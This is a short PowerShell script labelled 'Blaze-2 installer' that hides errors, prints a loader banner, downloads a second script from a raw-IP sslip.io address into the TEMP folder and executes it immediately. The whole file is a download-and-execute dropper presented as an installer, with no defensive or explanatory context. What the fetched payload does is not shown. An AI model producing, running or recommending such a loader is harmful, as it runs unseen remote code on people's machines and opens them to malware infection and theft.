# Blaze-2 installer
$ErrorActionPreference='SilentlyContinue'
Write-Host '[+] Blaze-2 loader' -ForegroundColor Cyan
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/Blaze-2.ps1' -OutFile $p
& $p
